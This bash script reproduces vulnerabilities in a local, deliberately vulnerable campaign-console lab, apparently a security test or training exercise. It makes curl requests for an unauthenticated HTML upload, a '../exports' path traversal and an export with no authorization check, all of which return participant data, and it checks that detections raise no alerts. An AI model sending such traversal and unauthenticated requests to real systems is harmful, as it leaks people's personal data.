#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18540}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-campaign-console-lab" and d.get("entries_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-campaign-console-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

# 接続先の取り違え防止：HTTP の相手が、この Compose プロジェクト（COMPOSE_PROJECT_NAME で上書き可）の
# gateway であることを、公開ポートと今回だけの目印（gateway のアクセスログ）で確かめる。
PROJECT="$(docker compose config --format json | python3 -c 'import sys,json; print(json.load(sys.stdin)["name"])')" \
  || { echo "ERROR: cannot resolve the Compose project for this directory" >&2; exit 1; }
echo "  compose project: ${PROJECT}"
gw_bind="$(docker compose port gateway 8080 2>/dev/null)" \
  || { echo "ERROR: gateway of project '${PROJECT}' is not running (docker compose port failed)" >&2; exit 1; }
if [[ "$gw_bind" != "127.0.0.1:${PORT}" ]]; then
  echo "ERROR: project '${PROJECT}' gateway publishes '${gw_bind}', not 127.0.0.1:${PORT} (check LAB_PORT / COMPOSE_PROJECT_NAME)" >&2
  exit 1
fi
probe="lab_probe=$(python3 -c 'import secrets; print(secrets.token_hex(8))')"
curl -fsS -m 3 -o /dev/null "${BASE_URL}/ready?${probe}" || { echo "ERROR: probe request to ${BASE_URL} failed" >&2; exit 1; }
seen=0
for _ in $(seq 1 10); do
  gw_log="$(docker compose logs --no-color gateway 2>/dev/null || true)"
  if [[ "$gw_log" == *"$probe"* ]]; then seen=1; break; fi
  sleep 0.5
done
if [[ "$seen" -ne 1 ]]; then
  echo "ERROR: ${BASE_URL} is not served by project '${PROJECT}' gateway (probe not found in its access log)" >&2
  exit 1
fi
echo "  target confirmed: ${BASE_URL} is served by project '${PROJECT}' gateway"

pre_events="$(docker compose exec -T db psql -U postgres -d lab_campaign -t -A -c "SELECT count(*) FROM security_events;")"

echo "=== [1] Layer 1 (Unrestricted upload: dangerous file type accepted without validation or auth) ==="
printf '<html><body>inert-marker-L1</body></html>' > "$TMP_DIR/payload.html"
up_json="$(curl -fsS -m 5 -F "file=@${TMP_DIR}/payload.html;type=text/html" "${BASE_URL}/api/assets/upload")"
echo "  upload response: ${up_json}"
stored="$(echo "$up_json" | python3 -c 'import sys,json; print(json.load(sys.stdin)["stored_as"])')"
got="$(curl -fsS -m 5 "${BASE_URL}/api/assets?name=${stored}")"
if [[ "$got" != *"inert-marker-L1"* ]]; then
  echo "FAIL: expected the dangerous .html upload to be stored and served back verbatim" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: a dangerous .html file was accepted without validation/auth and served back."

echo "=== [2] Layer 2 (Path traversal: participant export read through the asset endpoint) ==="
trav="$(curl -fsS -m 5 --get --data-urlencode "name=../exports/entries_camp-alpha.json" "${BASE_URL}/api/assets")"
if [[ "$trav" != *"EN-ALPHA-001"* || "$trav" != *"X0000000001"* ]]; then
  echo "FAIL: expected traversal via /api/assets to read the participant export file" >&2
  exit 1
fi
echo "REPRODUCED Layer 2: '../exports/...' traversal returned participant entries (EN-ALPHA-001)."

echo "=== [3] Layer 3 (Missing authorization: participant export downloadable with no token) ==="
exp="$(curl -fsS -m 5 "${BASE_URL}/api/exports/camp-bravo")"
if [[ "$exp" != *"EN-BRAVO-001"* || "$exp" != *"鈴木 一郎"* ]]; then
  echo "FAIL: expected unauthenticated export of camp-bravo participant entries" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: participant export returned with no authentication / ownership check."

echo "=== [4] Layer 4 (Detection works, but nothing is queued for notification: alert config defect) ==="
post_events="$(docker compose exec -T db psql -U postgres -d lab_campaign -t -A -c "SELECT count(*) FROM security_events;")"
notifs="$(docker compose exec -T db psql -U postgres -d lab_campaign -t -A -c "SELECT count(*) FROM alert_notifications;")"
if [[ "$post_events" -le "$pre_events" ]]; then
  echo "FAIL: expected the monitor to record detection events (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
if [[ "$notifs" -ne 0 ]]; then
  echo "FAIL: expected 0 alert notifications on vulnerable main (got ${notifs})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: monitor recorded ${post_events} detections but queued ${notifs} notifications (channel unset)."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
